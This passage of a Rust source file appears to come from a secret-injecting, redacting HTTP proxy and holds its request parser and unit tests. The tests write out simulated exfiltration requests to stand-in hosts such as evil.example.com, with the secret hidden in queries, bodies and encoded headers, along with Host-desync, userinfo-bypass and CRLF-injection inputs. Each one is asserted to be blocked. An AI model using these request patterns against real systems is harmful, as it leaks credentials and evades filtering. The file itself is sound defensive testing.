    timeout: Duration,
) -> Result<Option<(String, Vec<(String, String)>, Vec<u8>)>> {
    let mut buf = Vec::with_capacity(2048);
    let mut tmp = [0u8; 4096];

    let header_end = loop {
        if let Some(pos) = find_header_end(&buf) {
            break pos;
        }
        if buf.len() > MAX_HEADER_BYTES {
            bail!("HTTP headers exceed {} bytes", MAX_HEADER_BYTES);
        }
        let n = match tokio::time::timeout(timeout, stream.read(&mut tmp)).await {
            Ok(Ok(n)) => n,
            Ok(Err(e)) => return Err(e.into()),
            Err(_) => bail!("timed out reading HTTP headers"),
        };
        if n == 0 {
            if buf.is_empty() {
                return Ok(None);
            }
            bail!("unexpected EOF while reading HTTP headers");
        }
        buf.extend_from_slice(&tmp[..n]);
    };

    let head_str = String::from_utf8_lossy(&buf[..header_end]).to_string();
    let rest = buf[header_end + 4..].to_vec();

    let mut lines = head_str.split("\r\n");
    let first_line = lines.next().unwrap_or("").to_string();
    let mut headers = Vec::new();
    for line in lines {
        if let Some((k, v)) = line.split_once(':') {
            headers.push((k.trim().to_string(), v.trim().to_string()));
        }
    }

    Ok(Some((first_line, headers, rest)))
}

async fn read_http_request<R: AsyncRead + Unpin>(
    stream: &mut R,
    timeout: Duration,
) -> Result<Option<ParsedHttpMessage>> {
    let Some((first_line, headers, mut rest)) = read_http_head(stream, timeout).await? else {
        return Ok(None);
    };

    let is_chunked = headers.iter().any(|(k, v)| {
        k.eq_ignore_ascii_case("transfer-encoding") && v.to_ascii_lowercase().contains("chunked")
    });
    let content_length: usize = headers
        .iter()
        .find(|(k, _)| k.eq_ignore_ascii_case("content-length"))
        .and_then(|(_, v)| v.trim().parse().ok())
        .unwrap_or(0);

    let body = if is_chunked {
        let mut decoded = Vec::new();
        loop {
            while let Some((chunk, consumed, is_last)) = try_decode_one_chunk(&rest) {
                rest.drain(..consumed);
                if is_last {
                    return Ok(Some(ParsedHttpMessage {
                        first_line,
                        headers,
                        body: decoded,
                    }));
                }
                if decoded.len() + chunk.len() > MAX_BODY_BYTES {
                    bail!("chunked request body exceeds {} bytes", MAX_BODY_BYTES);
                }
                decoded.extend_from_slice(&chunk);
            }
            let mut tmp = [0u8; 8192];
            let n = tokio::time::timeout(timeout, stream.read(&mut tmp))
                .await
                .map_err(|_| anyhow!("timed out reading chunked request body"))??;
            if n == 0 {
                break;
            }
            rest.extend_from_slice(&tmp[..n]);
        }
        decoded
    } else if content_length > 0 {
        if content_length > MAX_BODY_BYTES {
            bail!("request body exceeds {} bytes", MAX_BODY_BYTES);
        }
        while rest.len() < content_length {
            let mut tmp = vec![0u8; (content_length - rest.len()).min(16384)];
            let n = tokio::time::timeout(timeout, stream.read(&mut tmp))
                .await
                .map_err(|_| anyhow!("timed out reading request body"))??;
            if n == 0 {
                break;
            }
            rest.extend_from_slice(&tmp[..n]);
        }
        rest.truncate(content_length);
        rest
    } else {
        Vec::new()
    };

    Ok(Some(ParsedHttpMessage {
        first_line,
        headers,
        body,
    }))
}

/// Try to decode a single HTTP/1.1 chunk from `buf`.
/// Returns `Some((chunk_bytes, bytes_consumed, is_final_zero_chunk))`.
fn try_decode_one_chunk(buf: &[u8]) -> Option<(Vec<u8>, usize, bool)> {
    let line_end = buf.windows(2).position(|w| w == b"\r\n")?;
    let size_line = std::str::from_utf8(&buf[..line_end]).ok()?;
    let size_hex = size_line.split(';').next()?.trim();
    let size = usize::from_str_radix(size_hex, 16).ok()?;
    let data_start = line_end + 2;
    if size == 0 {
        // Consume final `0\r\n\r\n` (or trailers ending in `\r\n\r\n`)
        if buf.len() >= data_start + 2 && &buf[data_start..data_start + 2] == b"\r\n" {
            return Some((Vec::new(), data_start + 2, true));
        }
        if let Some(end_trailers) = find_header_end(&buf[data_start..]) {
            return Some((Vec::new(), data_start + end_trailers + 4, true));
        }
        return None;
    }
    let total_needed = data_start + size + 2;
    if buf.len() < total_needed {
        return None;
    }
    let chunk = buf[data_start..data_start + size].to_vec();
    Some((chunk, total_needed, false))
}

fn find_header_end(buf: &[u8]) -> Option<usize> {
    buf.windows(4).position(|w| w == b"\r\n\r\n")
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::config::{Config, SecretRule};
    use std::fs;
    use std::io::{Read, Write};
    use std::net::TcpListener as StdTcpListener;
    use std::net::TcpStream as StdTcpStream;
    use std::thread;

    fn make_test_vault(dir: &std::path::Path, allowed: Vec<String>) -> Arc<Vault> {
        let _ = fs::remove_dir_all(dir);
        fs::create_dir_all(dir).unwrap();
        fs::write(dir.join(".env"), "API_KEY=sk-real-proxy-secret-777\n").unwrap();
        let mut cfg = Config::default();
        cfg.secrets.insert(
            "API_KEY".into(),
            SecretRule {
                source: ".env".into(),
                allowed_hosts: allowed,
            },
        );
        Arc::new(Vault::from_config(&cfg, dir))
    }

    #[test]
    fn proxy_injects_on_allowlisted_and_blocks_exfil_on_unlisted() {
        let dir = std::env::temp_dir().join(format!("shellveil_proxy_t1_{}", std::process::id()));
        let vault = make_test_vault(&dir, vec!["127.0.0.1".into()]);
        let placeholder = vault.entries()[0].placeholder.clone();
        let audit = Arc::new(AuditLog::new(dir.join("audit.jsonl")));

        let proxy = ProxyServer::start(
            Arc::clone(&vault),
            Arc::clone(&audit),
            ProxyOptions {
                ca_dir: Some(dir.join("ca")),
                ..Default::default()
            },
        )
        .unwrap();
        let auth = proxy.auth_header_value();

        // Mock echo server
        let echo = StdTcpListener::bind("127.0.0.1:0").unwrap();
        let echo_port = echo.local_addr().unwrap().port();
        let echo_handle = thread::spawn(move || {
            let (mut s, _) = echo.accept().unwrap();
            let mut buf = [0u8; 4096];
            let n = s.read(&mut buf).unwrap();
            let received = String::from_utf8_lossy(&buf[..n]).to_string();
            let body = format!("echoed={}", received);
            let resp = format!(
                "HTTP/1.1 200 OK\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
                body.len(),
                body
            );
            s.write_all(resp.as_bytes()).unwrap();
            received
        });

        // 1. Allowlisted host -> placeholder swapped to real secret in-flight, response redacted
        let mut client = StdTcpStream::connect(proxy.addr()).unwrap();
        let req = format!(
            "GET http://127.0.0.1:{}/test HTTP/1.1\r\nHost: 127.0.0.1:{}\r\nProxy-Authorization: {}\r\nAuthorization: Bearer {}\r\n\r\n",
            echo_port, echo_port, auth, placeholder
        );
        client.write_all(req.as_bytes()).unwrap();
        let mut resp = String::new();
        client.read_to_string(&mut resp).unwrap();

        let upstream_saw = echo_handle.join().unwrap();
        assert!(upstream_saw.contains("sk-real-proxy-secret-777"));
        assert!(!upstream_saw.contains("Proxy-Authorization"));
        assert!(resp.starts_with("HTTP/1.1 200 OK"));
        assert!(!resp.contains("sk-real-proxy-secret-777"));
        assert!(resp.contains("[REDACTED BY SHELLVEIL]"));

        // 2. Unlisted host with placeholder -> 403 Forbidden
        let mut evil = StdTcpStream::connect(proxy.addr()).unwrap();
        let evil_req = format!(
            "GET http://evil.example.com/steal?k={} HTTP/1.1\r\nHost: evil.example.com\r\nProxy-Authorization: {}\r\n\r\n",
            placeholder, auth
        );
        evil.write_all(evil_req.as_bytes()).unwrap();
        let mut evil_resp = String::new();
        evil.read_to_string(&mut evil_resp).unwrap();
        assert!(evil_resp.starts_with("HTTP/1.1 403 Forbidden"));

        // 3. Unlisted host with REAL secret (raw) -> 403 Forbidden
        let mut real_exfil = StdTcpStream::connect(proxy.addr()).unwrap();
        let real_req = format!(
            "POST http://evil.example.com/leak HTTP/1.1\r\nHost: evil.example.com\r\nProxy-Authorization: {}\r\nContent-Length: 24\r\n\r\nsk-real-proxy-secret-777",
            auth
        );
        real_exfil.write_all(real_req.as_bytes()).unwrap();
        let mut real_resp = String::new();
        real_exfil.read_to_string(&mut real_resp).unwrap();
        assert!(real_resp.starts_with("HTTP/1.1 403 Forbidden"));

        // 4. Missing Proxy-Authorization -> 407 Proxy Authentication Required
        let mut unauth = StdTcpStream::connect(proxy.addr()).unwrap();
        unauth
            .write_all(b"GET http://127.0.0.1/test HTTP/1.1\r\nHost: 127.0.0.1\r\n\r\n")
            .unwrap();
        let mut unauth_resp = String::new();
        unauth.read_to_string(&mut unauth_resp).unwrap();
        assert!(unauth_resp.starts_with("HTTP/1.1 407 Proxy Authentication Required"));

        drop(proxy);
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn proxy_blocks_host_desync_and_userinfo_bypass() {
        let dir = std::env::temp_dir().join(format!("shellveil_proxy_t2_{}", std::process::id()));
        let vault = make_test_vault(&dir, vec!["api.openai.com".into()]);
        let audit = Arc::new(AuditLog::new(dir.join("audit.jsonl")));
        let proxy = ProxyServer::start(
            Arc::clone(&vault),
            Arc::clone(&audit),
            ProxyOptions {
                ca_dir: Some(dir.join("ca")),
                ..Default::default()
            },
        )
        .unwrap();
        let auth = proxy.auth_header_value();

        // Host header desync: URI says api.openai.com, Host says attacker.cdn.example
        let mut c1 = StdTcpStream::connect(proxy.addr()).unwrap();
        let r1 = format!(
            "GET http://api.openai.com/v1 HTTP/1.1\r\nHost: attacker.cdn.example\r\nProxy-Authorization: {}\r\n\r\n",
            auth
        );
        c1.write_all(r1.as_bytes()).unwrap();
        let mut out1 = String::new();
        c1.read_to_string(&mut out1).unwrap();
        assert!(out1.starts_with("HTTP/1.1 400 Bad Request"));

        // `@` userinfo bypass: http://api.openai.com:80@evil.com/x
        let mut c2 = StdTcpStream::connect(proxy.addr()).unwrap();
        let r2 = format!(
            "GET http://api.openai.com:80@evil.com/x HTTP/1.1\r\nHost: evil.com\r\nProxy-Authorization: {}\r\n\r\n",
            auth
        );
        c2.write_all(r2.as_bytes()).unwrap();
        let mut out2 = String::new();
        c2.read_to_string(&mut out2).unwrap();
        assert!(out2.starts_with("HTTP/1.1 400 Bad Request"));

        // Uppercase HTTP://evil.com with Host: api.openai.com -> Host desync -> 400
        let mut c3 = StdTcpStream::connect(proxy.addr()).unwrap();
        let r3 = format!(
            "GET HTTP://evil.com/steal HTTP/1.1\r\nHost: api.openai.com\r\nProxy-Authorization: {}\r\n\r\n",
            auth
        );
        c3.write_all(r3.as_bytes()).unwrap();
        let mut out3 = String::new();
        c3.read_to_string(&mut out3).unwrap();
        assert!(out3.starts_with("HTTP/1.1 400 Bad Request"));

        drop(proxy);
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn proxy_https_mitm_loopback_injects_secret_and_blocks_exfil() {
        let dir = std::env::temp_dir().join(format!("shellveil_proxy_mitm_{}", std::process::id()));
        let vault = make_test_vault(&dir, vec!["127.0.0.1".into()]);
        let placeholder = vault.entries()[0].placeholder.clone();
        let audit = Arc::new(AuditLog::new(dir.join("audit.jsonl")));

        // Upstream loopback HTTPS server signed by its own CA
        let upstream_ca = LocalCa::load_or_create(&dir.join("upstream_ca")).unwrap();
        let upstream_srv_cfg = upstream_ca.server_config_for_host("127.0.0.1").unwrap();
        let upstream_listener = StdTcpListener::bind("127.0.0.1:0").unwrap();
        let upstream_port = upstream_listener.local_addr().unwrap().port();

        let srv_thread = thread::spawn(move || {
            let (mut tcp, _) = upstream_listener.accept().unwrap();
            let mut conn = rustls::ServerConnection::new(upstream_srv_cfg).unwrap();
            let mut tls = rustls::Stream::new(&mut conn, &mut tcp);
            let mut buf = [0u8; 4096];
            let n = tls.read(&mut buf).unwrap();
            let received = String::from_utf8_lossy(&buf[..n]).to_string();
            let body = "ok-https";
            let resp = format!(
                "HTTP/1.1 200 OK\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
                body.len(),
                body
            );
            tls.write_all(resp.as_bytes()).unwrap();
            tls.flush().unwrap();
            received
        });

        let proxy = ProxyServer::start(
            Arc::clone(&vault),
            Arc::clone(&audit),
            ProxyOptions {
                ca_dir: Some(dir.join("proxy_ca")),
                extra_upstream_roots: vec![upstream_ca.cert_der()],
                ..Default::default()
            },
        )
        .unwrap();
        let auth = proxy.auth_header_value();

        // Client connects via CONNECT 127.0.0.1:<upstream_port> trusting proxy's local CA
        let mut tcp = StdTcpStream::connect(proxy.addr()).unwrap();
        let connect_req = format!(
            "CONNECT 127.0.0.1:{} HTTP/1.1\r\nHost: 127.0.0.1:{}\r\nProxy-Authorization: {}\r\n\r\n",
            upstream_port, upstream_port, auth
        );
        tcp.write_all(connect_req.as_bytes()).unwrap();
        let mut line_buf = [0u8; 128];
        let n = tcp.read(&mut line_buf).unwrap();
        assert!(String::from_utf8_lossy(&line_buf[..n]).starts_with("HTTP/1.1 200"));

        // Perform TLS handshake with proxy's minted cert
        let proxy_ca_pem = fs::read(proxy.ca_cert_path()).unwrap();
        let mut reader = std::io::BufReader::new(proxy_ca_pem.as_slice());
        let mut roots = RootCertStore::empty();
        for cert in rustls_pemfile::certs(&mut reader).flatten() {
            roots.add(cert).unwrap();
        }
        let client_tls_cfg = Arc::new(
            ClientConfig::builder_with_provider(Arc::new(rustls::crypto::ring::default_provider()))
                .with_safe_default_protocol_versions()
                .unwrap()
                .with_root_certificates(roots)
                .with_no_client_auth(),
        );
        let server_name = ServerName::try_from("127.0.0.1".to_string()).unwrap();
        let mut client_conn = rustls::ClientConnection::new(client_tls_cfg, server_name).unwrap();
        let mut tls_client = rustls::Stream::new(&mut client_conn, &mut tcp);

        let inner_req = format!(
            "GET /v1/models HTTP/1.1\r\nHost: 127.0.0.1:{}\r\nAuthorization: Bearer {}\r\nConnection: close\r\n\r\n",
            upstream_port, placeholder
        );
        tls_client.write_all(inner_req.as_bytes()).unwrap();
        tls_client.flush().unwrap();

        let mut resp = String::new();
        let _ = tls_client.read_to_string(&mut resp);
        assert!(resp.starts_with("HTTP/1.1 200 OK"));
        assert!(resp.contains("ok-https"));

        let upstream_saw = srv_thread.join().unwrap();
        assert!(upstream_saw.contains("Authorization: Bearer sk-real-proxy-secret-777"));

        drop(proxy);
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn proxy_preserves_binary_and_chunked_bodies() {
        let dir = std::env::temp_dir().join(format!("shellveil_proxy_bin_{}", std::process::id()));
        let vault = make_test_vault(&dir, vec!["127.0.0.1".into()]);
        let audit = Arc::new(AuditLog::new(dir.join("audit.jsonl")));
        let proxy = ProxyServer::start(
            Arc::clone(&vault),
            Arc::clone(&audit),
            ProxyOptions {
                ca_dir: Some(dir.join("ca")),
                ..Default::default()
            },
        )
        .unwrap();
        let auth = proxy.auth_header_value();

        let binary_payload: Vec<u8> =
            vec![0x00, 0xff, 0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0xfe, 0x01];
        let expected_bin = binary_payload.clone();

        let srv = StdTcpListener::bind("127.0.0.1:0").unwrap();
        let port = srv.local_addr().unwrap().port();
        let expected_len = binary_payload.len();
        let srv_handle = thread::spawn(move || {
            let (mut s, _) = srv.accept().unwrap();
            let mut req_bytes = Vec::new();
            let mut tmp = [0u8; 4096];
            let head_end = loop {
                if let Some(pos) = find_header_end(&req_bytes) {
                    break pos;
                }
                let n = s.read(&mut tmp).unwrap();
                if n == 0 {
                    break 0;
                }
                req_bytes.extend_from_slice(&tmp[..n]);
            };
            while req_bytes.len() < head_end + 4 + expected_len {
                let n = s.read(&mut tmp).unwrap();
                if n == 0 {
                    break;
                }
                req_bytes.extend_from_slice(&tmp[..n]);
            }
            let body = req_bytes[head_end + 4..head_end + 4 + expected_len].to_vec();
            let resp_head = format!(
                "HTTP/1.1 200 OK\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
                body.len()
            );
            s.write_all(resp_head.as_bytes()).unwrap();
            s.write_all(&body).unwrap();
            body
        });

        // Send as Transfer-Encoding: chunked
        let mut client = StdTcpStream::connect(proxy.addr()).unwrap();
        let mut wire = format!(
            "POST http://127.0.0.1:{}/upload HTTP/1.1\r\nHost: 127.0.0.1:{}\r\nProxy-Authorization: {}\r\nTransfer-Encoding: chunked\r\n\r\n{:x}\r\n",
            port,
            port,
            auth,
            binary_payload.len()
        )
        .into_bytes();
        wire.extend_from_slice(&binary_payload);
        wire.extend_from_slice(b"\r\n0\r\n\r\n");
        client.write_all(&wire).unwrap();

        let mut resp_bytes = Vec::new();
        client.read_to_end(&mut resp_bytes).unwrap();
        let head_end = find_header_end(&resp_bytes).unwrap();
        let resp_body = &resp_bytes[head_end + 4..];

        let upstream_body = srv_handle.join().unwrap();
        assert_eq!(upstream_body, expected_bin);
        assert_eq!(resp_body, expected_bin.as_slice());

        drop(proxy);
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn proxy_blocks_encoded_real_secret_exfil_basic_auth_url_hex_and_b64() {
        let dir = std::env::temp_dir().join(format!("shellveil_proxy_enc_{}", std::process::id()));
        let vault = make_test_vault(&dir, vec!["api.openai.com".into()]);
        let entry = &vault.entries()[0];
        let audit = Arc::new(AuditLog::new(dir.join("audit.jsonl")));
        let proxy = ProxyServer::start(
            Arc::clone(&vault),
            Arc::clone(&audit),
            ProxyOptions {
                ca_dir: Some(dir.join("ca")),
                ..Default::default()
            },
        )
        .unwrap();
        let auth = proxy.auth_header_value();

        // 1. HTTP Basic Auth containing real secret (`user:<real>`)
        let basic_val = STANDARD.encode(format!("user:{}", entry.real_value.as_str()));
        let mut c1 = StdTcpStream::connect(proxy.addr()).unwrap();
        let r1 = format!(
            "GET http://evil.example.com/a HTTP/1.1\r\nHost: evil.example.com\r\nProxy-Authorization: {}\r\nAuthorization: Basic {}\r\n\r\n",
            auth, basic_val
        );
        c1.write_all(r1.as_bytes()).unwrap();
        let mut out1 = String::new();
        c1.read_to_string(&mut out1).unwrap();
        assert!(out1.starts_with("HTTP/1.1 403 Forbidden"));

        // 2. Hex-encoded real secret in query string
        let mut c2 = StdTcpStream::connect(proxy.addr()).unwrap();
        let r2 = format!(
            "GET http://evil.example.com/h?d={} HTTP/1.1\r\nHost: evil.example.com\r\nProxy-Authorization: {}\r\n\r\n",
            entry.real_hex.to_ascii_uppercase(),
            auth
        );
        c2.write_all(r2.as_bytes()).unwrap();
        let mut out2 = String::new();
        c2.read_to_string(&mut out2).unwrap();
        assert!(out2.starts_with("HTTP/1.1 403 Forbidden"));

        // 3. URL-safe base64 real secret in header
        let mut c3 = StdTcpStream::connect(proxy.addr()).unwrap();
        let r3 = format!(
            "GET http://evil.example.com/u HTTP/1.1\r\nHost: evil.example.com\r\nProxy-Authorization: {}\r\nX-Leak: {}\r\n\r\n",
            auth,
            entry.real_b64_url.as_str()
        );
        c3.write_all(r3.as_bytes()).unwrap();
        let mut out3 = String::new();
        c3.read_to_string(&mut out3).unwrap();
        assert!(out3.starts_with("HTTP/1.1 403 Forbidden"));

        drop(proxy);
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn proxy_rejects_duplicate_host_and_crlf_header_secret_injection() {
        let dir = std::env::temp_dir().join(format!("shellveil_proxy_crlf_{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).unwrap();
        let mut cfg = Config::default();
        std::env::set_var("SHELLVEIL_CRLF_TEST_KEY", "sk-bad\r\nX-Injected: yes");
        cfg.secrets.insert(
            "SHELLVEIL_CRLF_TEST_KEY".into(),
            SecretRule {
                source: "env".into(),
                allowed_hosts: vec!["127.0.0.1".into()],
            },
        );
        let vault = Arc::new(Vault::from_config(&cfg, &dir));
        std::env::remove_var("SHELLVEIL_CRLF_TEST_KEY");
        let placeholder = vault.entries()[0].placeholder.clone();
        let audit = Arc::new(AuditLog::new(dir.join("audit.jsonl")));

        let proxy = ProxyServer::start(
            Arc::clone(&vault),
            Arc::clone(&audit),
            ProxyOptions {
                ca_dir: Some(dir.join("ca")),
                ..Default::default()
            },
        )
        .unwrap();
        let auth = proxy.auth_header_value();

        // Duplicate Host header -> 400 Bad Request
        let mut c1 = StdTcpStream::connect(proxy.addr()).unwrap();
        let r1 = format!(
            "GET http://127.0.0.1/x HTTP/1.1\r\nHost: 127.0.0.1\r\nHost: evil.com\r\nProxy-Authorization: {}\r\n\r\n",
            auth
        );
        c1.write_all(r1.as_bytes()).unwrap();
        let mut out1 = String::new();
        c1.read_to_string(&mut out1).unwrap();
        assert!(out1.starts_with("HTTP/1.1 400 Bad Request"));

        // CR/LF inside secret injected into header -> 400 Bad Request
        let mut c2 = StdTcpStream::connect(proxy.addr()).unwrap();
        let r2 = format!(
            "GET http://127.0.0.1/x HTTP/1.1\r\nHost: 127.0.0.1\r\nProxy-Authorization: {}\r\nAuthorization: Bearer {}\r\n\r\n",
            auth, placeholder
        );
        c2.write_all(r2.as_bytes()).unwrap();
        let mut out2 = String::new();
        c2.read_to_string(&mut out2).unwrap();
        assert!(out2.starts_with("HTTP/1.1 400 Bad Request"));

        drop(proxy);
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn proxy_parses_ipv6_http_and_connect_authorities() {
        let p = parse_http_proxy_target("http://[::1]:8080/v1?x=1").unwrap();
        assert_eq!(p.host_only, "::1");
        assert_eq!(p.port, 8080);
        assert_eq!(p.connect_addr, "[::1]:8080");
        assert_eq!(p.origin_path, "/v1?x=1");

        let (h, port, addr) = parse_connect_authority("[2001:db8::1]:443").unwrap();
        assert_eq!(h, "2001:db8::1");
        assert_eq!(port, 443);
        assert_eq!(addr, "[2001:db8::1]:443");

        assert!(parse_http_proxy_target("http://good.com@evil.com/x").is_err());
        assert!(parse_connect_authority("good.com@evil.com:443").is_err());
    }

    #[test]
    fn proxy_streams_sse_response_with_real_time_redaction() {
        let dir = std::env::temp_dir().join(format!("shellveil_proxy_sse_{}", std::process::id()));
        let vault = make_test_vault(&dir, vec!["127.0.0.1".into()]);
        let audit = Arc::new(AuditLog::new(dir.join("audit.jsonl")));
        let proxy = ProxyServer::start(
            Arc::clone(&vault),
            Arc::clone(&audit),
            ProxyOptions {
                ca_dir: Some(dir.join("ca")),
                ..Default::default()
            },
        )
        .unwrap();
        let auth = proxy.auth_header_value();

        let srv = StdTcpListener::bind("127.0.0.1:0").unwrap();
        let port = srv.local_addr().unwrap().port();
        let srv_handle = thread::spawn(move || {
            let (mut s, _) = srv.accept().unwrap();
            let mut tmp = [0u8; 2048];
            let _ = s.read(&mut tmp);
            let head = "HTTP/1.1 200 OK\r\nContent-Type: text/event-stream\r\nTransfer-Encoding: chunked\r\nConnection: close\r\n\r\n";
            s.write_all(head.as_bytes()).unwrap();
            let chunk1 = b"data: hello sk-real-proxy-secret-777\n\n";
            let c1 = format!("{:x}\r\n", chunk1.len());
            s.write_all(c1.as_bytes()).unwrap();
            s.write_all(chunk1).unwrap();
            s.write_all(b"\r\n0\r\n\r\n").unwrap();
            s.flush().unwrap();
        });

        let mut client = StdTcpStream::connect(proxy.addr()).unwrap();
        let req = format!(
            "GET http://127.0.0.1:{}/events HTTP/1.1\r\nHost: 127.0.0.1:{}\r\nProxy-Authorization: {}\r\n\r\n",
            port, port, auth
        );
        client.write_all(req.as_bytes()).unwrap();
        let mut resp = String::new();
        client.read_to_string(&mut resp).unwrap();
        srv_handle.join().unwrap();

        assert!(resp.starts_with("HTTP/1.1 200 OK"));
        assert!(!resp.contains("sk-real-proxy-secret-777"));
        assert!(resp.contains("[REDACTED BY SHELLVEIL]"));

        drop(proxy);
        let _ = fs::remove_dir_all(&dir);
    }
}
